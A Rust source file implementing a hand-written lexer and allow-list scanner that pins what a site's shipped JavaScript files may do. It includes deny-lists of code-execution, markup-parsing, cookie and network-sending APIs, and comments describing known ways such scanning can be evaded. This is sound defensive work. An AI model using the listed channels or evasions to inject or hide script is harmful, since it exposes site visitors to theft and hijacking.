//! What a script `cb` ships may do, pinned by a scan the tests run over each shipped script:
//! `research.js`, `lib.js` and `enhance.js`, each against its own row of [`SCRIPTS`] (a test
//! checks that these are exactly the `.js` files the site ships).
//!
//! The scan is a tripwire for edits, not a proof. What stops injected or hidden code at run
//! time is the Content-Security-Policy every page carries (`html::CSP`): only the site's own
//! script files run, nothing is evaluated from a string, no inline script, style or handler
//! applies, and nothing is loaded from or sent to another origin. The policy does NOT stop
//! navigation: a script that runs can still send the visitor elsewhere (`location`, a link it
//! clicks), and it does not limit what a script does to the page it is on. Those are what
//! this scan, the scripts' own run-time checks and review are for.
//!
//! The principle is allow-by-construction.
//! - **Globals are an allow-list.** Every identifier that is not a keyword, a member (after a
//!   `.`), an object key or a name the script declares is a global, and must be listed in the
//!   script's row ([`Expect::globals`], plus the [`BASE`] every script may use) together with
//!   the exact member path it reaches (`document.getElementById`, `Object.prototype.
//!   hasOwnProperty.call`, `navigator.clipboard.writeText`). Anything else reached from a
//!   global is refused, and so is an assignment to a global path the row does not mark
//!   writable. A name of the window's own ([`WINDOW_NAMES`], `on…`, its constructors: see
//!   [`is_window_name`]) is a global wherever it appears, declared or not, and declaring one
//!   is refused: `parent`, `top`, `name` or `status` never pass as locals.
//! - **The DOM goes through pinned helpers.** `el(tag, cls, text)` (and research's `svg`) are
//!   the only callers of `document.createElement(tag)` / `document.createElementNS(SVG, tag)`;
//!   each first checks `has(TAGS, tag)` at run time, and `TAGS` is one frozen literal whose
//!   names are in [`ALLOWED_TAGS`]. `el` is the only place a class is set, after checking it
//!   is plain words. `attr(e, key, value)` holds the only `setAttribute` call; it refuses a
//!   name not in the frozen `ATTRS` literal (names in [`ALLOWED_ATTRS`]) and sends every
//!   `href` through `safeUrl`. The words in [`PIN_WORDS`] may appear only inside the exact
//!   texts a row pins, each the number of times it says: this is also how the few navigation
//!   and storage calls a script needs are allowed (`location.replace(legacy)` right after
//!   `CB.legacyTarget`, one `history.replaceState` to a `CB.filterHash`, `localStorage` under
//!   one key, `document.execCommand("copy")`).
//! - **Regular expressions are pinned.** A `/` is read as a regex only where it starts one of
//!   the row's [`Expect::regexes`] (exact text and count) in a place JavaScript also reads a
//!   regex; every other `/` outside strings and comments is a division, and a division
//!   followed by a quote, a backtick or `/` (on its line, before the next `/`) is refused.
//! - Text goes in through `textContent`. A request is only one of the row's [`Expect::fetches`]
//!   spellings, a timer takes a function, and `querySelector(All)` takes one string literal.
//!
//! What remains a deny-list: the identifiers in [`FORBIDDEN`] (refused anywhere, as a
//! variable, member or key), the members in [`FORBIDDEN_MEMBERS`] (refused after a `.`, on
//! any object: the URL- and window-reaching properties of elements, documents and events,
//! which a local reaches without naming a global), a member read with a quoted key
//! (`a["onclick"]`), a call through a computed member (`a[k](…)`), an assignment to a
//! computed member of anything but the script's own plain maps, template literals, a
//! backslash outside a literal (an escape such as `eval` spells an identifier the
//! matcher would not see), U+2028, U+2029 and carriage returns anywhere (JavaScript ends a
//! line at them, this lexer does not), and URLs other than `https://github.com/…` (the SVG
//! namespace aside) or any `javascript:` in a literal.
//!
//! Before matching, comments are removed and the contents of string and regular-expression
//! literals are blanked (their text is checked separately), so a forbidden word in a comment
//! or a message does not fail, and a quoted key cannot hide a member.
//!
//! What the scan cannot guarantee, in plain words:
//! - It is a hand-written lexer, not a JavaScript parser. Where it and a JavaScript engine
//!   disagree about where a string, comment or regular expression starts or ends, code can
//!   hide from it. The rules above close the disagreements known to us (regex against
//!   division, line terminators, escapes); others may exist.
//! - It reads text; it does not run, scope or type-check the script. It cannot see what value
//!   flows into an allowed call, and its notion of a declared name ignores scope.
//! - A key built from literals at run time (`"ownerDoc" + "ument"`) read with a computed
//!   member (`e[k]`) reaches any property, and a computed read followed by `.call` reaches
//!   any function: such a chain on a DOM object can reach the document, the window or a
//!   navigation the deny-lists name. Only the CSP (for loading and evaluating) and review
//!   (for the rest) stand behind that.
//!
//! The run-time checks in `el`, `svg` and `attr` are what actually stop a data-derived element
//! or attribute name.
//!
//! Every message reads `<script>:<line>: [<rule>] …` (`<script>: [<rule>] …` when it is about
//! the whole file); the rule names are the `R_*` constants.

const R_BACKSLASH: &str = "backslash";
const R_TEMPLATE: &str = "template-literal";
const R_UNTERMINATED: &str = "unterminated-string";
const R_WORD: &str = "forbidden-word";
const R_MEMBER: &str = "forbidden-member";
const R_GLOBAL: &str = "global";
const R_DECLARE: &str = "declares-global";
const R_PIN: &str = "pinned";
const R_GUARD: &str = "guard";
const R_TIMER: &str = "timer";
const R_FETCH: &str = "fetch";
const R_SELECTOR: &str = "selector";
const R_OPEN: &str = "open";
const R_CONST: &str = "reassigned";
const R_BRACKET: &str = "bracket";
const R_TABLE: &str = "table";
const R_LITERAL: &str = "literal";
const R_REGEX: &str = "regex";
const R_DIVISION: &str = "division";
const R_LINE: &str = "line-terminator";

/// Identifiers no shipped script may use anywhere (variable, member or key), with why.
pub(crate) const FORBIDDEN: &[(&str, &str)] = &[
    ("innerHTML", "parses a string as markup"),
    ("outerHTML", "parses a string as markup"),
    ("insertAdjacentHTML", "parses a string as markup"),
    ("insertAdjacentElement", "places nodes outside the helpers"),
    ("createContextualFragment", "parses a string as markup"),
    ("DOMParser", "parses a string as markup"),
    ("setHTMLUnsafe", "parses a string as markup"),
    ("parseHTMLUnsafe", "parses a string as markup"),
    ("srcdoc", "parses a string as markup"),
    ("writeln", "parses a string as markup"),
    ("eval", "runs a string as code"),
    ("Function", "compiles a string as code"),
    ("setInterval", "a timer (use setTimeout(function …))"),
    ("setAttributeNS", "sets an attribute outside attr()"),
    ("removeAttributeNode", "edits attributes outside attr()"),
    ("setAttributeNode", "sets an attribute outside attr()"),
    (
        "getAttributeNode",
        "an attribute node's value can be set outside attr()",
    ),
    (
        "style",
        "an inline style (the stylesheet is the only style)",
    ),
    (
        "cssText",
        "an inline style (the stylesheet is the only style)",
    ),
    ("classList", "a class outside el()"),
    ("cookie", "document.cookie"),
    ("domain", "document.domain"),
    ("import", "loads code"),
    ("importScripts", "loads code"),
    ("postMessage", "talks to another window"),
    ("XMLHttpRequest", "a request outside the pinned fetch"),
    ("WebSocket", "a connection to another origin"),
    ("EventSource", "a connection to another origin"),
    ("sendBeacon", "a request outside the pinned fetch"),
    ("Audio", "a request to any URL"),
    ("Worker", "loads code"),
    ("SharedWorker", "loads code"),
    ("globalThis", "reaches the global object by another name"),
    ("self", "reaches the global object by another name"),
    ("constructor", "reaches Function through a prototype"),
    ("__proto__", "rewrites a prototype"),
    ("defineProperty", "rewrites an object's behaviour"),
    ("setPrototypeOf", "rewrites a prototype"),
    (
        "getOwnPropertyDescriptor",
        "reaches a function by a string key",
    ),
    ("Reflect", "reaches a property by a string key"),
    ("Proxy", "intercepts property access"),
    ("pushState", "changes the address to any URL"),
    ("navigation", "the Navigation API: goes to any URL"),
    ("navigate", "goes to any URL"),
    (
        "assign",
        "location.assign on a location reached another way",
    ),
];

/// Members no shipped script may use on any object (after a `.`), with why: they reach a URL
/// outside `attr()`, or another document or window, from a local the global allow-list
/// cannot see. `.on<lowercase>` handlers are refused as well. `.parent` is not listed (it is a
/// data field in research.js); `window.parent` is refused by the global allow-list.
pub(crate) const FORBIDDEN_MEMBERS: &[(&str, &str)] = &[
    ("href", "a URL outside attr()"),
    ("src", "a URL outside attr()"),
    ("action", "a URL outside attr()"),
    ("formAction", "a URL outside attr()"),
    ("hostname", "a URL part outside attr()"),
    ("host", "a URL part outside attr()"),
    ("protocol", "a URL part outside attr()"),
    ("ping", "a URL outside attr()"),
    (
        "attributes",
        "an attribute's value can be set outside attr()",
    ),
    ("write", "parses a string as markup"),
    ("document", "reaches a document from an object"),
    ("window", "reaches a window from an object"),
    ("ownerDocument", "reaches the document from a node"),
    ("getRootNode", "reaches the document from a node"),
    ("defaultView", "reaches the window from a document"),
    ("contentWindow", "reaches another window"),
    ("contentDocument", "reaches another document"),
    ("opener", "reaches another window"),
    ("top", "reaches another window"),
    ("frames", "reaches another window"),
    ("view", "reaches the window from an event"),
];

/// Words that may appear only inside the exact texts a script's row pins (see
/// [`Expect::pins`]); a script whose row pins none of a word's texts may not use it at all.
const PIN_WORDS: &[&str] = &[
    "setAttribute",
    "createElement",
    "createElementNS",
    "className",
    "ATTRS",
    "TAGS",
    "execCommand",
    "location",
    "history",
    "replaceState",
    "localStorage",
    "sessionStorage",
];

/// Element names a script's `TAGS` table may list.
pub(crate) const ALLOWED_TAGS: &[&str] = &[
    "a", "bdi", "button", "code", "dd", "details", "dialog", "div", "dl", "dt", "em", "h2", "h3",
    "h4", "input", "label", "li", "ol", "option", "p", "pre", "section", "select", "small", "span",
    "strong", "summary", "table", "tbody", "td", "th", "thead", "time", "tr", "ul", "svg", "g",
    "line", "circle", "rect", "path", "polyline", "text", "title",
];

/// Attribute names a script's `ATTRS` table may list; `aria-*` and `data-*` are also allowed.
/// No `on*` handler, no `style`, no URL attribute but `href` (which `attr` checks).
pub(crate) const ALLOWED_ATTRS: &[&str] = &[
    "class",
    "id",
    "type",
    "role",
    "tabindex",
    "for",
    "value",
    "href",
    "rel",
    "download",
    "scope",
    "title",
    "hidden",
    "viewBox",
    "width",
    "height",
    "x",
    "y",
    "x1",
    "x2",
    "y1",
    "y2",
    "cx",
    "cy",
    "r",
    "d",
    "points",
    "text-anchor",
    "transform",
    "visibility",
];

/// A global and the member paths a script may reach from it: `""` the global itself (a call,
/// `typeof`, a test), `"a.b"` exactly that path (read or called), `"a.b ="` that path
/// assigned, `"*"` any path.
type Global = (&'static str, &'static [&'static str]);

/// Globals every script may use.
const BASE: &[Global] = &[
    (
        "Object",
        &["freeze", "create", "keys", "prototype.hasOwnProperty.call"],
    ),
    ("Array", &["isArray", "prototype.forEach.call"]),
    ("JSON", &["parse"]),
    ("Math", &["*"]),
    ("Number", &["", "isInteger"]),
    ("String", &[""]),
    ("Date", &["", "now", "parse"]),
    ("Error", &[""]),
    ("isFinite", &[""]),
    ("isNaN", &[""]),
    ("encodeURIComponent", &[""]),
    ("decodeURIComponent", &[""]),
];

/// Names of the window's own properties (and the JavaScript built-ins), lower-case ones listed
/// here and the rest by [`is_window_name`]'s patterns. Each is a GLOBAL wherever it appears:
/// a script may not declare one, and a use must be on the script's allow-list. So `parent`,
/// `top`, `name` or `status` never pass as locals. Assembled from node's
/// `Object.getOwnPropertyNames(globalThis)` (its Node-only modules and `require`/`module`/
/// `process`/`Buffer` left out, as no browser has them) and the browser `Window` members.
const WINDOW_NAMES: &[&str] = &[
    // the window and its other names
    "window",
    "self",
    "globalThis",
    "parent",
    "top",
    "frames",
    "opener",
    "frameElement",
    "length",
    "closed",
    "name",
    "status",
    "origin",
    "event",
    "external",
    "navigation",
    "clientInformation",
    "chrome",
    // objects it holds
    "document",
    "location",
    "history",
    "navigator",
    "localStorage",
    "sessionStorage",
    "indexedDB",
    "caches",
    "cookieStore",
    "crypto",
    "performance",
    "screen",
    "visualViewport",
    "customElements",
    "speechSynthesis",
    "trustedTypes",
    "scheduler",
    "launchQueue",
    "documentPictureInPicture",
    "sharedStorage",
    "fence",
    "styleMedia",
    "console",
    "locationbar",
    "menubar",
    "personalbar",
    "scrollbars",
    "statusbar",
    "toolbar",
    // its numbers and flags
    "innerWidth",
    "innerHeight",
    "outerWidth",
    "outerHeight",
    "scrollX",
    "scrollY",
    "pageXOffset",
    "pageYOffset",
    "screenX",
    "screenY",
    "screenLeft",
    "screenTop",
    "devicePixelRatio",
    "isSecureContext",
    "crossOriginIsolated",
    "originAgentCluster",
    "credentialless",
    "defaultStatus",
    "offscreenBuffering",
    // its functions
    "alert",
    "confirm",
    "prompt",
    "print",
    "open",
    "close",
    "stop",
    "focus",
    "blur",
    "postMessage",
    "requestAnimationFrame",
    "cancelAnimationFrame",
    "requestIdleCallback",
    "cancelIdleCallback",
    "getComputedStyle",
    "getSelection",
    "matchMedia",
    "moveBy",
    "moveTo",
    "resizeBy",
    "resizeTo",
    "scroll",
    "scrollBy",
    "scrollTo",
    "find",
    "queueMicrotask",
    "setTimeout",
    "clearTimeout",
    "setInterval",
    "clearInterval",
    "atob",
    "btoa",
    "fetch",
    "createImageBitmap",
    "structuredClone",
    "reportError",
    "showOpenFilePicker",
    "showSaveFilePicker",
    "showDirectoryPicker",
    "getScreenDetails",
    "queryLocalFonts",
    "webkitRequestAnimationFrame",
    "webkitCancelAnimationFrame",
    // JavaScript's global functions and values
    "eval",
    "escape",
    "unescape",
    "isFinite",
    "isNaN",
    "parseFloat",
    "parseInt",
    "decodeURI",
    "decodeURIComponent",
    "encodeURI",
    "encodeURIComponent",
];

/// Whether `w` names a property of the window: [`WINDOW_NAMES`], an `on…` event handler, or
/// an upper-case name (every constructor the window holds, `Image`, `Option`, `Audio`,
/// `Document`, `HTMLElement` …, is one) that is not a script's own constant. A script's own
/// upper-case names are constants written in capitals and underscores (`ROOT`, `ATTRS`,
/// `OUTCOME_LABELS`) or one capital (`R`); no window property is spelled so.
fn is_window_name(w: &str) -> bool {
    let constant = w
        .bytes()
        .all(|b| b.is_ascii_uppercase() || b.is_ascii_digit() || b == b'_');
    let handler =
        w.len() > 2 && w.starts_with("on") && w[2..].bytes().all(|b| b.is_ascii_lowercase());
    WINDOW_NAMES.contains(&w)
        || handler
        || (w.as_bytes().first().is_some_and(u8::is_ascii_uppercase) && !constant)
}

/// Words that are never globals.
const KEYWORDS: &[&str] = &[
    "break",
    "case",
    "catch",
    "const",
    "continue",
    "default",
    "delete",
    "do",
    "else",
    "false",
    "finally",
    "for",
    "function",
    "if",
    "in",
    "instanceof",
    "let",
    "new",
    "null",
    "of",
    "return",
    "switch",
    "throw",
    "true",
    "try",
    "typeof",
    "var",
    "void",
    "while",
    "arguments",
    "undefined",
    "NaN",
    "Infinity",
];

/// What one shipped script may do.
pub(crate) struct Expect {
    pub name: &'static str,
    /// Globals beyond [`BASE`], each with the member paths it may reach.
    globals: &'static [Global],
    /// `(word, exact text, count)`: each appearance of a [`PIN_WORDS`] word must sit inside one
    /// of its texts, and each text appears exactly `count` times (`None`: any number).
    pins: &'static [(&'static str, &'static str, Option<usize>)],
    /// Text (comments removed) the script must contain.
    guards: &'static [&'static str],
    /// The script's regular expression literals, exact text with flags, and how many times
    /// each appears: the only places a `/` is read as a regex (any other is a division).
    regexes: &'static [(&'static str, usize)],
    /// The only `fetch` spellings, besides `typeof fetch`.
    fetches: &'static [&'static str],
    /// Whether the script has the `ATTRS` / `TAGS` tables (and so its own DOM helpers).
    tables: bool,
    /// The script's own plain maps: the only objects a computed member may be assigned on.
    data_maps: &'static [&'static str],
    /// Names assigned only by their one `var`.
    consts: &'static [&'static str],
}

/// The pins and guards of the DOM helpers `el`/`attr` (shared by research.js and enhance.js).
const HELPER_GUARDS: &[&str] = &[
    "var ATTRS = Object.freeze({",
    "var TAGS = Object.freeze({",
    "if (!has(ATTRS, key)) throw",
    "if (key === \"href\") {",
    "value = safeUrl(value);",
    "if (!has(TAGS, tag)) throw",
    "if (!/^[a-z][a-z0-9 -]*$/.test(cls)) throw",
];

pub(crate) const RESEARCH_JS: Expect = Expect {
    name: "research.js",
    globals: &[
        (
            "document",
            &[
                "getElementById",
                "body.getAttribute",
                "body.appendChild",
                "createElement",
                "createElementNS",
                "createTextNode",
            ],
        ),
        ("window", &["innerWidth", "addEventListener", "matchMedia"]),
        ("matchMedia", &[""]),
        ("setTimeout", &[""]),
        ("clearTimeout", &[""]),
        ("fetch", &[""]),
    ],
    pins: &[
        ("setAttribute", "e.setAttribute(key, value)", Some(1)),
        ("createElement", "document.createElement(tag)", Some(1)),
        (
            "createElementNS",
            "document.createElementNS(SVG, tag)",
            Some(1),
        ),
        ("className", "e.className = cls", Some(1)),
        ("ATTRS", "has(ATTRS, key)", Some(1)),
        ("TAGS", "has(TAGS, tag)", Some(2)),
    ],
    guards: HELPER_GUARDS,
    regexes: &[
        (r"/^(\.\.\/)*$/", 1),
        (r"/^https:\/\/github\.com\/[A-Za-z0-9._~\/-]*$/", 1),
        (r"/^(\.\.\/)*/", 1),
        (
            r"/^[A-Za-z0-9_-][A-Za-z0-9._-]*(\/[A-Za-z0-9_-][A-Za-z0-9._-]*)*$/",
            1,
        ),
        (r"/^[a-z][a-z0-9 -]*$/", 1),
        (r"/-/g", 1),
        (r"/^diffs\/[A-Za-z0-9._-]+\/[A-Za-z0-9._-]+\.patch$/", 1),
        (r"/\n$/", 1),
        (r"/^diff --git /", 1),
        (r"/^diff --git a\/(.*) b\/(.*)$/", 1),
        (r"/^(--- |\+\+\+ |index )/", 1),
        (
            r"/^(new file|deleted file|similarity|rename |old mode|new mode|Binary )/",
            1,
        ),
    ],
    fetches: &["fetch(ROOT + diffPath(path))"],
    tables: true,
    data_maps: &["R", "slots", "out", "kids", "seen"],
    consts: &["ROOT"],
};

/// The one legacy redirect: to the target `CB.legacyTarget` checked, on the same line.
const LEGACY_REDIRECT: &str = "var legacy = CB.legacyTarget(location.hash, slugs); \
                               if (legacy !== null) location.replace(legacy);";
/// The one change of address: the filter's own hash, on this document.
const FILTER_HASH: &str = "history.replaceState(null, \"\", CB.filterHash(f));";
const THEME_GET: &str = "localStorage.getItem(\"cb-theme\")";
const THEME_SET: &str = "localStorage.setItem(\"cb-theme\", t)";
const COPY_FALLBACK: &str = "document.execCommand(\"copy\")";

pub(crate) const ENHANCE_JS: Expect = Expect {
    name: "enhance.js",
    globals: &[
        (
            "CB",
            &[
                "",
                "relTime",
                "parseFilter",
                "filterHash",
                "rowMatches",
                "legacyTarget",
                "safeGithubUrl",
                "prUrl",
                "prsFor",
            ],
        ),
        (
            "document",
            &[
                "getElementById",
                "body.getAttribute",
                "documentElement",
                "querySelector",
                "querySelectorAll",
                "createElement",
                "createTextNode",
                "createRange",
                "execCommand",
                "addEventListener",
            ],
        ),
        ("window", &["addEventListener", "getSelection"]),
        ("location", &["hash", "replace"]),
        ("history", &["replaceState"]),
        ("localStorage", &["getItem", "setItem"]),
        ("navigator", &["clipboard", "clipboard.writeText"]),
        ("setTimeout", &[""]),
        ("clearTimeout", &[""]),
        ("fetch", &[""]),
    ],
    pins: &[
        ("setAttribute", "e.setAttribute(key, value)", Some(1)),
        ("createElement", "document.createElement(tag)", Some(1)),
        ("className", "e.className = cls", Some(1)),
        ("ATTRS", "has(ATTRS, key)", Some(1)),
        ("TAGS", "has(TAGS, tag)", Some(1)),
        ("location", "location.hash", None),
        ("location", LEGACY_REDIRECT, Some(1)),
        ("history", FILTER_HASH, Some(1)),
        ("replaceState", FILTER_HASH, Some(1)),
        ("localStorage", THEME_GET, Some(1)),
        ("localStorage", THEME_SET, Some(1)),
        ("execCommand", COPY_FALLBACK, Some(1)),
    ],
    guards: HELPER_GUARDS,
    regexes: &[
        (r"/^(\.\.\/)*$/", 1),
        (r"/^[a-z][a-z0-9 -]*$/", 1),
        (r"/^([a-z0-9-]+)\/index\.html$/", 1),
        (r"/^[a-z0-9-]+$/", 1),
    ],
    fetches: &["fetch(ROOT + \"state.json\", { cache: \"no-store\" })"],
    tables: true,
    data_maps: &[],
    consts: &["ROOT"],
};

pub(crate) const LIB_JS: Expect = Expect {
    name: "lib.js",
    globals: &[
        ("module", &["", "exports", "exports ="]),
        ("window", &["CB ="]),
    ],
    pins: &[],
    guards: &["var CB = Object.freeze({"],
    regexes: &[
        (r"/^[a-z0-9](?:[a-z0-9-]{0,62}[a-z0-9])?$/", 1),
        (
            r"/^[A-Za-z0-9-]{1,39}\/(?!\.\.?$)[A-Za-z0-9._-]{1,100}$/",
            1,
        ),
        (r"/^\d{4}-\d\d-\d\dT/", 1),
        (r"/^https:\/\/github\.com\/[A-Za-z0-9._~\/-]*$/", 1),
        (r"/^[1-9][0-9]{0,9}$/", 1),
    ],
    fetches: &[],
    tables: false,
    data_maps: &[],
    consts: &["CB"],
};

/// Every shipped script with its row.
pub(crate) const SCRIPTS: &[(&Expect, &str)] = &[
    (&RESEARCH_JS, super::RESEARCH),
    (&ENHANCE_JS, super::ENHANCE),
    (&LIB_JS, super::LIB),
];

/// `bad`'s place for a problem about the whole file.
const WHOLE: usize = usize::MAX;

/// The SVG namespace: the one `http://` literal a script may hold.
const SVG_NS: &str = "http://www.w3.org/2000/svg";

/// A script with comments removed (`plain`) and, in `blank`, string and regex contents (and
/// regex flags) replaced by spaces as well; both the same length as the source. `literals`
/// holds each string and regex literal's text and where it starts.
struct Lexed {
    plain: Vec<u8>,
    blank: Vec<u8>,
    literals: Vec<(usize, String)>,
    /// How many times each of the row's pinned regular expressions was read as one.
    regex_counts: Vec<usize>,
    problems: Vec<(Option<usize>, &'static str, String)>,
}

fn is_ident(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_' || b == b'$'
}

/// Whether a `/` after code `before` is where JavaScript reads a regular expression: after an
/// operator or opening bracket, or a keyword that takes an expression. Not after `)`, `]` or
/// `}`, where either reading is possible (`if (x) /re/` against `(a) / b`; a block against an
/// object literal): a pinned regex there is refused rather than guessed at.
fn regex_may_start(before: &[u8]) -> bool {
    let trimmed = before.trim_ascii_end();
    match trimmed.last() {
        None => true,
        Some(b) if b"(,=:[!&|?{;+-*%<>~^".contains(b) => {
            // `x++ /` and `x-- /` are divisions.
            !(trimmed.ends_with(b"++") || trimmed.ends_with(b"--"))
        }
        Some(b) if is_ident(*b) => {
            let start = trimmed
                .iter()
                .rposition(|b| !is_ident(*b))
                .map_or(0, |i| i + 1);
            matches!(
                &trimmed[start..],
                b"return"
                    | b"typeof"
                    | b"case"
                    | b"else"
                    | b"throw"
                    | b"do"
                    | b"in"
                    | b"of"
                    | b"void"
                    | b"delete"
                    | b"new"
                    | b"instanceof"
                    | b"yield"
                    | b"await"
            )
        }
        _ => false,
    }
}

/// Lexes `src`. A regular expression is read only where it is one of `regexes` (exact text,
/// flags included) AND JavaScript would read a regex there; every other `/` outside strings
/// and comments is a division. A division whose right operand starts with a quote, a backtick
/// or `/`, or that is followed on its line by a quote or backtick before the next `/`, is
/// refused: that is where a JavaScript engine could read a regex containing a quote that this
/// lexer would take as the start of a string over real code.
fn lex(src: &str, regexes: &[(&str, usize)]) -> Lexed {
    let s = src.as_bytes();
    let mut plain = s.to_vec();
    let mut blank = s.to_vec();
    let mut literals = Vec::new();
    let mut regex_counts = vec![0; regexes.len()];
    let mut problems = Vec::new();
    for (at, c) in src.char_indices() {
        if matches!(c, '\u{2028}' | '\u{2029}' | '\r') {
            problems.push((
                Some(at),
                R_LINE,
                format!("{c:?}: a line terminator this lexer does not treat as one"),
            ));
        }
    }
    let mut i = 0;
    let wipe = |v: &mut Vec<u8>, from: usize, to: usize| {
        for b in &mut v[from.min(s.len())..to.min(s.len())] {
            if *b != b'\n' {
                *b = b' ';
            }
        }
    };
    while i < s.len() {
        match s[i] {
            b'/' if s.get(i + 1) == Some(&b'/') => {
                let end = s[i..]
                    .iter()
                    .position(|b| *b == b'\n')
                    .map_or(s.len(), |n| i + n);
                wipe(&mut plain, i, end);
                wipe(&mut blank, i, end);
                i = end;
            }
            b'/' if s.get(i + 1) == Some(&b'*') => {
                let end = src[i + 2..].find("*/").map_or(s.len(), |n| i + 2 + n + 2);
                wipe(&mut plain, i, end);
                wipe(&mut blank, i, end);
                i = end;
            }
            b'/' => {
                // The longest pinned text here, not followed by more flags.
                let pin = (0..regexes.len())
                    .filter(|&k| {
                        let re = regexes[k].0;
                        src[i..].starts_with(re)
                            && !s.get(i + re.len()).copied().is_some_and(is_ident)
                    })
                    .max_by_key(|&k| regexes[k].0.len());
                match pin {
                    Some(k) if regex_may_start(&blank[..i]) => {
                        let re = regexes[k].0;
                        let close = re.rfind('/').unwrap_or(0);
                        regex_counts[k] += 1;
                        literals.push((i, re[1..close].to_string()));
                        // The pattern and the flags: neither is code.
                        wipe(&mut blank, i + 1, i + re.len());
                        i += re.len();
                    }
                    Some(_) => {
                        problems.push((
                            Some(i),
                            R_REGEX,
                            "a pinned regular expression where JavaScript may read a division"
                                .into(),
                        ));
                        i += 1;
                    }
                    None => {
                        // A division. Its right operand, and the rest of its line up to the
                        // next `/`, must not hold what a regex reading would hide behind.
                        let next = s[i + 1..]
                            .iter()
                            .position(|b| !b.is_ascii_whitespace() && *b != b'=')
                            .map(|n| s[i + 1 + n]);
                        let line_end = s[i + 1..]
                            .iter()
                            .position(|b| *b == b'\n')
                            .map_or(s.len(), |n| i + 1 + n);
                        let until = s[i + 1..line_end]
                            .iter()
                            .position(|b| *b == b'/')
                            .map_or(line_end, |n| i + 1 + n);
                        if matches!(next, Some(b'"' | b'\'' | b'`' | b'/'))
                            || s[i + 1..until]
                                .iter()
                                .any(|b| matches!(b, b'"' | b'\'' | b'`'))
                        {
                            problems.push((
                                Some(i),
                                R_DIVISION,
                                "a `/` that is not one of this script's pinned regular \
                                 expressions, before a quote, backtick or `/`"
                                    .into(),
                            ));
                        }
                        i += 1;
                    }
                }
            }
            q @ (b'"' | b'\'' | b'`') => {
                if q == b'`' {
                    problems.push((Some(i), R_TEMPLATE, "a template literal".into()));
                }
                let mut j = i + 1;
                while j < s.len() && s[j] != q {
                    if s[j] == b'\\' {
                        j += 1;
                    } else if s[j] == b'\n' && q != b'`' {
                        problems.push((Some(i), R_UNTERMINATED, "an unterminated string".into()));
                        break;
                    }
                    j += 1;
                }
                literals.push((i, String::from_utf8_lossy(&s[i + 1..j.min(s.len())]).into()));
                wipe(&mut blank, i + 1, j);
                i = j + 1;
            }
            _ => i += 1,
        }
    }
    Lexed {
        plain,
        blank,
        literals,
        regex_counts,
        problems,
    }
}

/// Each identifier in `code`: (start, end).
fn identifiers(code: &[u8]) -> Vec<(usize, usize)> {
    let mut out = Vec::new();
    let mut i = 0;
    while i < code.len() {
        if is_ident(code[i]) && (i == 0 || !is_ident(code[i - 1])) {
            let end = code[i..]
                .iter()
                .position(|b| !is_ident(*b))
                .map_or(code.len(), |n| i + n);
            if !code[i].is_ascii_digit() {
                out.push((i, end));
            }
            i = end;
        } else {
            i += 1;
        }
    }
    out
}

/// The next non-space byte at or after `i`, and its index.
fn next_byte(code: &[u8], i: usize) -> Option<(usize, u8)> {
    code[i.min(code.len())..]
        .iter()
        .position(|b| !b.is_ascii_whitespace())
        .map(|n| (i + n, code[i + n]))
}

/// The last non-space byte before `i`.
fn prev_byte(code: &[u8], i: usize) -> Option<u8> {
    code[..i]
        .iter()
        .rev()
        .copied()
        .find(|b| !b.is_ascii_whitespace())
}

/// The identifier ending just before `i` (spaces skipped), if any.
fn prev_word(code: &[u8], i: usize) -> &str {
    let end = code[..i]
        .iter()
        .rposition(|b| !b.is_ascii_whitespace())
        .map_or(0, |e| e + 1);
    let start = code[..end]
        .iter()
        .rposition(|b| !is_ident(*b))
        .map_or(0, |s| s + 1);
    std::str::from_utf8(&code[start..end]).unwrap_or("")
}

/// Whether the code at `i` (spaces skipped) assigns: `=` (not `==`/`=>`), `op=`, `++`, `--`.
fn assigns_at(code: &[u8], i: usize) -> bool {
    let Some((j, c)) = next_byte(code, i) else {
        return false;
    };
    let d = code.get(j + 1).copied();
    match c {
        b'=' => !matches!(d, Some(b'=' | b'>')),
        b'+' | b'-' if d == Some(c) => true,
        b'+' | b'-' | b'*' | b'/' | b'%' | b'&' | b'|' | b'^' => {
            d == Some(b'=') || (d == Some(c) && code.get(j + 2) == Some(&b'='))
        }
        _ => false,
    }
}

/// The member path after an identifier ending at `b` (`.a.b`, spaces allowed), and where it
/// ends.
fn member_path(code: &[u8], b: usize) -> (String, usize) {
    let mut path = String::new();
    let mut at = b;
    while let Some((i, b'.')) = next_byte(code, at) {
        let Some((s, c)) = next_byte(code, i + 1) else {
            break;
        };
        if !is_ident(c) || c.is_ascii_digit() {
            break;
        }
        let e = code[s..]
            .iter()
            .position(|b| !is_ident(*b))
            .map_or(code.len(), |n| s + n);
        if !path.is_empty() {
            path.push('.');
        }
        path.push_str(std::str::from_utf8(&code[s..e]).unwrap_or(""));
        at = e;
    }
    (path, at)
}

/// Every name the script declares (`var`/`let`/`const`, function names and parameters,
/// `catch` bindings), with where. Scope is ignored.
fn declared(code: &[u8]) -> Vec<(usize, String)> {
    let ids = identifiers(code);
    let word = |(a, b): (usize, usize)| std::str::from_utf8(&code[a..b]).unwrap_or("");
    let mut out = Vec::new();
    for (n, &(a, b)) in ids.iter().enumerate() {
        match word((a, b)) {
            "var" | "let" | "const" => {
                // Names at depth 0 after the keyword or a comma, up to `;` or a closing bracket.
                let mut depth = 0i32;
                let mut expect = true;
                let mut i = b;
                while i < code.len() {
                    match code[i] {
                        b'(' | b'[' | b'{' => depth += 1,
                        b')' | b']' | b'}' => {
                            depth -= 1;
                            if depth < 0 {
                                break;
                            }
                        }
                        b';' if depth == 0 => break,
                        b',' if depth == 0 => expect = true,
                        c if is_ident(c) && expect && depth == 0 => {
                            let e = code[i..]
                                .iter()
                                .position(|b| !is_ident(*b))
                                .map_or(code.len(), |m| i + m);
                            out.push((i, word((i, e)).to_string()));
                            expect = false;
                            i = e;
                            continue;
                        }
                        c if !c.is_ascii_whitespace() && depth == 0 => expect = false,
                        _ => {}
                    }
                    i += 1;
                }
            }
            "function" | "catch" if prev_byte(code, a) != Some(b'.') => {
                if let Some(&(s, e)) = ids.get(n + 1) {
                    if code[b..s].iter().all(u8::is_ascii_whitespace) && word((a, b)) == "function"
                    {
                        out.push((s, word((s, e)).to_string()));
                    }
                }
                let Some(open) = code[b..].iter().position(|c| *c == b'(').map(|p| b + p) else {
                    continue;
                };
                let close = code[open..]
                    .iter()
                    .position(|c| *c == b')')
                    .map_or(code.len(), |p| open + p);
                for &(s, e) in ids.iter().filter(|(s, _)| *s > open && *s < close) {
                    if matches!(prev_byte(code, s), Some(b'(' | b',')) {
                        out.push((s, word((s, e)).to_string()));
                    }
                }
            }
            _ => {}
        }
    }
    out
}

